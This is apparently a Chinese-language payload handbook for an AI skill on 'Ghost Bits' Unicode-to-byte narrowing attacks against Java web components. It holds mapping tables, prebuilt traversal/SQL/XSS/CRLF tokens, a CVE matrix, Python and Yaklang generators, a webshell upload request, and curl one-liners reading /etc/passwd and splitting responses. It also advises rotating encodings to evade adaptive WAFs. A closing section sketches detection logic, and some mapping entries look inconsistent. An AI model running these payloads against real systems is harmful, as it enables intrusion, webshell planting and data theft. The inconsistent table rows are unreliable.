# Ghost Bits Cast 攻击 — 载荷手册

> **加载判据**：需 (a) 完整 low-byte→Unicode 映射表 (b) 组件/修复版本矩阵 (c) Python/Yaklang 载荷生成器 (d) 蓝队多视图归一化伪代码时加载（主 [SKILL.md](./SKILL.md) 已在上下文）。

## 1. LOW-BYTE → UNICODE 映射表
每字节两候选：Latin Extended-A（UTF-8 2 字节）与 CJK（3 字节，可融入"亚洲文本"分类器）；均可在 UTF-8 HTTP/JSON/SMTP 中无损往返。避免 `k` 落在 `0xD8..0xDF`（UTF-16 代理区）。格式：`字节 ASCII Latin码点 CJK码点`。
```
codepoint = (high_byte << 8) | low_byte = (k << 8) | T
```

### 1.1 控制/空白字节
```
0x00 NUL  Ā U+0100  間 U+9600   路径截断/日志清理
0x09 TAB  ĉ U+0109  闉 U+9609   头部折行
0x0A LF   Ċ U+010A  閊 U+960A   CRLF 注入
0x0D CR   č U+010D  閍 U+960D   CRLF 注入
0x1B ESC  ě U+011B  閛 U+961B   终端转义
```

### 1.2–1.4 可打印 ASCII 0x20–0x7E
```
0x20 SP  Ġ U+0120  阠 U+9620
0x21 !   ġ U+0121  阡 U+9621
0x22 "   Ģ U+0122  阢 U+9622
0x23 #   ģ U+0123  阣 U+9623
0x24 $   Ĥ U+0124  阤 U+9624
0x25 %   ĥ U+0125  严 U+4E25
0x26 &   Ħ U+0126  阦 U+9626
0x27 '   ħ U+0127  阧 U+9627
0x28 (   Ĩ U+0128  阨 U+9628
0x29 )   ĩ U+0129  阩 U+9629
0x2A *   Ī U+012A  阪 U+962A
0x2B +   ī U+012B  阫 U+962B
0x2C ,   Ĭ U+012C  阬 U+962C
0x2D -   ĭ U+012D  阭 U+962D
0x2E .   Į U+012E  阮 U+962E
0x2F /   į U+012F  阯 U+962F
0x30 0   İ U+0130  丰 U+4E30
0x31 1   ı U+0131  失 U+5931
0x32 2   Ĳ U+0132  甲 U+7532
0x33 3   ĳ U+0133  耳 U+8033
0x34 4   Ĵ U+0134  阴 U+9634
0x35 5   ĵ U+0135  阵 U+9635
0x36 6   Ķ U+0136  阶 U+9636
0x37 7   ķ U+0137  阷 U+9637
0x38 8   ĸ U+0138  阸 U+9638
0x39 9   Ĺ U+0139  阹 U+9639
0x3A :   ĺ U+013A  阺 U+963A
0x3B ;   Ļ U+013B  阻 U+963B
0x3C <   ļ U+013C  阼 U+963C
0x3D =   Ľ U+013D  阽 U+963D
0x3E >   ľ U+013E  阾 U+963E
0x3F ?   Ŀ U+013F  阿 U+963F
0x40 @   ŀ U+0140  䁀 U+4040
0x41 A   Ł U+0141  䁁 U+4041
0x42 B   ł U+0142  䁂 U+4042
0x43 C   Ń U+0143  䁃 U+4043
0x44 D   ń U+0144  䁄 U+4044
0x45 E   Ņ U+0145  䁅 U+4045
0x46 F   ņ U+0146  䁆 U+4046
0x47 G   Ň U+0147  䁇 U+4047
0x48 H   ň U+0148  䁈 U+4048
0x49 I   ŉ U+0149  䁉 U+4049
0x4A J   Ŋ U+014A  䁊 U+404A
0x4B K   ŋ U+014B  䁋 U+404B
0x4C L   Ō U+014C  䁌 U+404C
0x4D M   ō U+014D  䁍 U+404D
0x4E N   Ŏ U+014E  䁎 U+404E
0x4F O   ŏ U+014F  䁏 U+404F
0x50 P   Ő U+0150  䁐 U+4050
0x51 Q   ő U+0151  䁑 U+4051
0x52 R   Œ U+0152  䁒 U+4052
0x53 S   œ U+0153  䁓 U+4053
0x54 T   Ŕ U+0154  䁔 U+4054
0x55 U   ŕ U+0155  䁕 U+4055
0x56 V   Ŗ U+0156  䁖 U+4056
0x57 W   ŗ U+0157  䁗 U+4057
0x58 X   Ř U+0158  䁘 U+4058
0x59 Y   ř U+0159  䁙 U+4059
0x5A Z   Ś U+015A  䁚 U+405A
0x5B [   ś U+015B  䁛 U+405B
0x5C \   Ŝ U+015C  䁜 U+405C
0x5D ]   ŝ U+015D  䁝 U+405D
0x5E ^   Ş U+015E  䁞 U+405E
0x5F _   ş U+015F  䁟 U+405F
0x60 `   Š U+0160  䁠 U+4060
0x61 a   š U+0161  ᙡ U+1661
0x62 b   Ţ U+0162  䁢 U+4062
0x63 c   ţ U+0163  㹣 U+3E63
0x64 d   Ť U+0164  䁤 U+4064
0x65 e   ť U+0165  来 U+6765
0x66 f   Ŧ U+0166  䁦 U+4066
0x67 g   ŧ U+0167  䁧 U+4067
0x68 h   Ũ U+0168  䁨 U+4068
0x69 i   ũ U+0169  䁩 U+4069
0x6A j   Ū U+016A  陪 U+966A
0x6B k   ū U+016B  䁫 U+406B
0x6C l   Ŭ U+016C  ౬ U+0C6C
0x6D m   ŭ U+016D  䁭 U+406D
0x6E n   Ů U+016E  陮 U+966E
0x6F o   ŭ U+016F  䁯 U+406F
0x70 p   Ű U+0170  䁰 U+4070
0x71 q   ű U+0171  䁱 U+4071
0x72 r   Ų U+0172  䁲 U+4072
0x73 s   ų U+0173  ⑳ U+2473
0x74 t   Ŵ U+0174  䁴 U+4074
0x75 u   ŵ U+0175  灵 U+7075
0x76 v   Ŷ U+0176  䁶 U+4076
0x77 w   ŷ U+0177  䁷 U+4077
0x78 x   Ÿ U+0178  䁸 U+4078
0x79 y   Ź U+0179  䁹 U+4079
0x7A z   ź U+017A  䁺 U+407A
0x7B {   Ż U+017B  䁻 U+407B
0x7C |   ż U+017C  䁼 U+407C
0x7D }   Ž U+017D  䁽 U+407D
0x7E ~   ž U+017E  䁾 U+407E
```

### 1.5 预构造的危险令牌
格式：`令牌 Latin CJK`。
```
..        ĮĮ               阮阮
../       ĮĮį              阮阮阯
..%2f     ĮĮĥ甲ŵ           阮阮严甲灵
class     ţŬšųų            㹣౬ᙡ⑳
select    ųťŬťţŴ           ⑳来౬来㹣䁴
union     ŵůŮŪū?           灵ů陮Ūů?
Runtime   ŔŵŮŴťŮť(mixed)    灵陮䁴来陮䁴(lower)
script    ųţŲťőŴ?           (assemble per byte)
<script>  ļųţŲťőŴľ?         (assemble per byte)
/etc/passwd ĮťŴţįŐšųųŴď?    阯来䁴ţ阯Őšųų䁴ď?
CRLF(\r\n) čĊ               閍閊 或 瘍瘊
@type     ŀŴŷŵť?           䁀䁴䁹灵来?
```
"?" = 需按上面行表现场推导（勿死记）；Latin/CJK 混用对学习型 WAF 混淆更好。

## 2. 受影响组件矩阵
修复版本为当时情况，依赖前核实厂商公告。格式：`组件 | 攻击面 | 家族 | CVE/问题 | 修复于`。
```
Apache Commons BCEL | ClassLoader RCE | A | 无 CVE;建议升级 | >=6.12.0
Jackson Databind | \uXXXX JSON SQLi | A+C | 建议升级 | 最新2.x
Fastjson | \u/\x 转义、autotype | C | 重新使能 CVE-2017-18349 链 | 最新2.x
Apache Tomcat | RFC2231 filename* 上传 | A | 建议升级 | 最新9/10/11
Spring Framework | URL 解码路径穿越 | A | CVE-2025-41242（PR #34673） | 查 Spring 公告
Spring Framework | class.module.classLoader | A | 重新使能 CVE-2022-22965 | 不适用(WAF过滤)
Jetty | URL 解码 %2> 折叠 | B | 重新使能 CVE-2023-32315 | 最新11.x/12.x
Undertow | URL 解码绕过 | A | 建议升级 | 最新
Vert.x | URL 解码+multipart | A | 建议升级 | 最新
Angus Mail/Jakarta Mail | SMTP CRLF | A | 重新使能 CVE-2025-57733 同类 | 最新
Apache HttpClient | 头部 CRLF | A | HTTPCLIENT-1974 / 1978 | >=4.5.10 或迁5
ActiveJ HTTP | 响应 CRLF | A | 建议升级 | 最新
JDK HttpServer | 响应拆分 | A | CVE-2026-21933 | 查 JDK 公告
Lettuce (Redis) | RESP CRLF | A | 建议升级 | 最新
Jodd | 路径穿越 | A | 建议升级 | 最新
XMLWriter | 标签/属性注入 | A | 建议升级 | 最新
GeoServer | 重新使能 RCE | B | 重新使能 CVE-2024-36401 | >=2.28.3
Openfire | 重新使能认证绕过 | B | 重新使能 CVE-2023-32315 | >=5.0.4
```

## 3. 载荷生成器

### 3.1 Python 生成器与替换器
```python
def ghost(target_byte: int, k: int = 0x01) -> str:
    if 0xD8 <= k <= 0xDF:
        raise ValueError("surrogate range, choose another k")
    return chr(((k & 0xFF) << 8) | (target_byte & 0xFF))
def to_ghost(payload: str, charset: str = "latin") -> str:
    if charset == "latin":
        k = 0x01
    elif charset == "cjk":
        k = 0x96
    else:
        raise ValueError("charset must be 'latin' or 'cjk'")
    return "".join(ghost(ord(ch), k) if ord(ch) < 0x80 else ch for ch in payload)
print(to_ghost("../../etc/passwd", "cjk"))
# -> 阮阮阯阮阮阯阱䁴ţ阯Őšųų䁴ď (mixed: k=0x96 only spans CJK)
print(ghost(0x6A, 0x96))  # 陪
print(ghost(0x40, 0x01))  # ŀ
```

### 3.2 Python UTF-8 线上字节视图
```python
def wire_bytes(payload: str) -> bytes:
    return payload.encode("utf-8")
def narrowed(payload: str) -> bytes:
    return bytes(ord(ch) & 0xFF for ch in payload)
s = to_ghost("union select 1", "cjk")
print(wire_bytes(s).hex())  # WAF 所见字节
print(narrowed(s))  # Java 重建: b'union select 1'
```

### 3.3 Yaklang — 用于 `poc.HTTP` 与 `fuzz`
```yak
// 关键词: ghost bits, char to byte narrowing, payload generator
func ghost(targetByte, k) {
    return string(rune(((k & 0xFF) << 8) | (targetByte & 0xFF)))
}
// 关键词: ghost bits, batch substitution, latin/cjk charset
func toGhost(payload, charset) {
    k = 0x01
    if charset == "cjk" { k = 0x96 }
    out = ""
    for ch in payload {
        if int(ch) < 0x80 { out += ghost(int(ch), k) } else { out += string(ch) }
    }
    return out
}
// 关键词: ghost bits, Tomcat filename upload bypass
func tomcatFilenameGhost(originalName) { return toGhost(originalName, "cjk") }
shell = tomcatFilenameGhost("shell.jsp")
log.info("ghost filename: %s", shell)
// 关键词: ghost bits, poc.HTTP request demo
raw = `POST /upload HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=----GB
Content-Disposition: form-data; name="file"; filename*="UTF-8''` + shell + `"

webshell-payload-bytes
------GB--
`
rsp, req, err = poc.HTTP(raw, poc.timeout(10), poc.https(false))
if err != nil { log.error("upload request failed: %v", err) }
```

### 3.4 Curl 单行命令（仅 Latin 变体）
```bash
# Tomcat filename* upload bypass
curl -k -X POST "https://target/upload" \
  -H 'Content-Type: multipart/form-data; boundary=GB' \
  --data-binary $'--GB\r\nContent-Disposition: form-data; name="file"; filename*=UTF-8\'\'shell.\xc5\xaasp\r\nContent-Type: application/octet-stream\r\n\r\n<%@ page import="java.util.*" %>\r\n--GB--\r\n'
# Spring URL traversal via 阮 (UTF-8 E9 98 AE)
curl -k "https://target/api/data?file=$(printf '\xe9\x98\xae\xe9\x98\xae\xe9\x98\xafetc\xe9\x98\xafpasswd')"
# Jetty %2> hex folding bypass
curl -k "https://target/setup/setup-s/%2%3E%2%3E/log.jsp"
# JDK HttpServer CRLF response splitting (CVE-2026-21933)
curl -k --get "https://target/echo" \
  --data-urlencode 'ref=Cu\xe7\x98\x8d\xe7\x98\x8aContent-Type: text/html\xe7\x98\x8d\xe7\x98\x8aContent-Length: 33\xe7\x98\x8d\xe7\x98\x8a\xe7\x98\x8d\xe7\x98\x8a<script>alert(1)</script>'
```
`Ū`=`\xc5\xaa`(U+016A,低字节 0x6A=`j`)；`阮`=`\xe9\x98\xae`(U+962E,低字节 0x2E=`.`)；`阯`=`\xe9\x98\xaf`(U+962F,低字节 0x2F=`/`)；`瘍`=`\xe7\x98\x8d`，`瘊`=`\xe7\x98\x8a`(CRLF)。

## 4. WAF / IDS 检测伪代码
蓝队规则应模拟后端所见；最小方案多视图检查：
```python
DANGEROUS_TOKENS_REGEX = compile_dangerous_tokens()  # ../, @type, etc.
def normalize_views(buf: bytes) -> dict:
    s = buf.decode("utf-8", errors="replace")
    return {
        "raw": s,
        "low_byte": "".join(chr(ord(c) & 0xFF) for c in s),
        "fullwidth_nfkc": unicodedata.normalize("NFKC", s),
        "url_decoded": strict_url_decode(s),
        "url_lax_hex": lax_hex_url_decode(s),  # mimic Jetty fromHexDigit
        "u_escape": unescape_u_escapes(s),
        "x_escape": unescape_x_escapes(s),  # mimic Fastjson \x default 0
        "base64_low": decode_base64_low_byte(s),
    }
def detect(buf: bytes) -> Alert | None:
    views = normalize_views(buf)
    for name, view in views.items():
        if DANGEROUS_TOKENS_REGEX.search(view):
            if name == "raw":
                return Alert("classic", view, severity="high")
            return Alert(f"ghost-bits:{name}", view, severity="high")
    return None
```
解码器辅助函数需严格实现：
```python
def lax_hex_url_decode(s: str) -> str:
    """Re-implement Jetty TypeUtil.fromHexDigit semantics."""
    out = []
    i = 0
    while i < len(s):
        c = s[i]
        if c == "%" and i + 2 < len(s):
            try:
                hi = jetty_lax_hex(s[i + 1])
                lo = jetty_lax_hex(s[i + 2])
                if 0 <= hi <= 15 and 0 <= lo <= 15:
                    out.append(chr((hi << 4) | lo))
                    i += 3
                    continue
            except Exception:
                pass
        out.append(c)
        i += 1
    return "".join(out)
def jetty_lax_hex(c: str) -> int:
    x = (ord(c) & 0x1F) + ((ord(c) >> 6) * 25) - 16
    return x  # 0..15 for legal digits; also returns 14 for '>'
```
```
ALERT IF:
    DANGEROUS_TOKEN matches in { low_byte_view UNION url_lax_hex_view UNION u_escape_view }
    AND DANGEROUS_TOKEN does NOT match in raw_view
```
对 `raw_view` 做减法可过滤合法全角内容并捕获全部 Family A/B/C 绕过。

## 5. 快速验证清单
```
[ ] Family A 字符替换：已知端点中把一个 '/' 替换为 '阯' → 与中性 X 基线对比 200/302/404。
[ ] Family B 测试：URL 路径中把一个 '%XX' 替换为 '%X>' 或 '%X^' → 与基线对比。
[ ] Family C 测试：发送 Unicode 转义含全角数字的 JSON body，例如 '\u\uFF12000'（0x2030 而非 ASCII）→ 与基线对比。
[ ] 上述任一项产生 body/状态码/长度/时序差异 → 切换到 SKILL 第 5 节中的逐配方载荷。
[ ] 始终记录每次替换所用候选 `k`；不同轮次间轮换 `k`，使自适应 WAF 无法针对单一字符特征匹配。
```
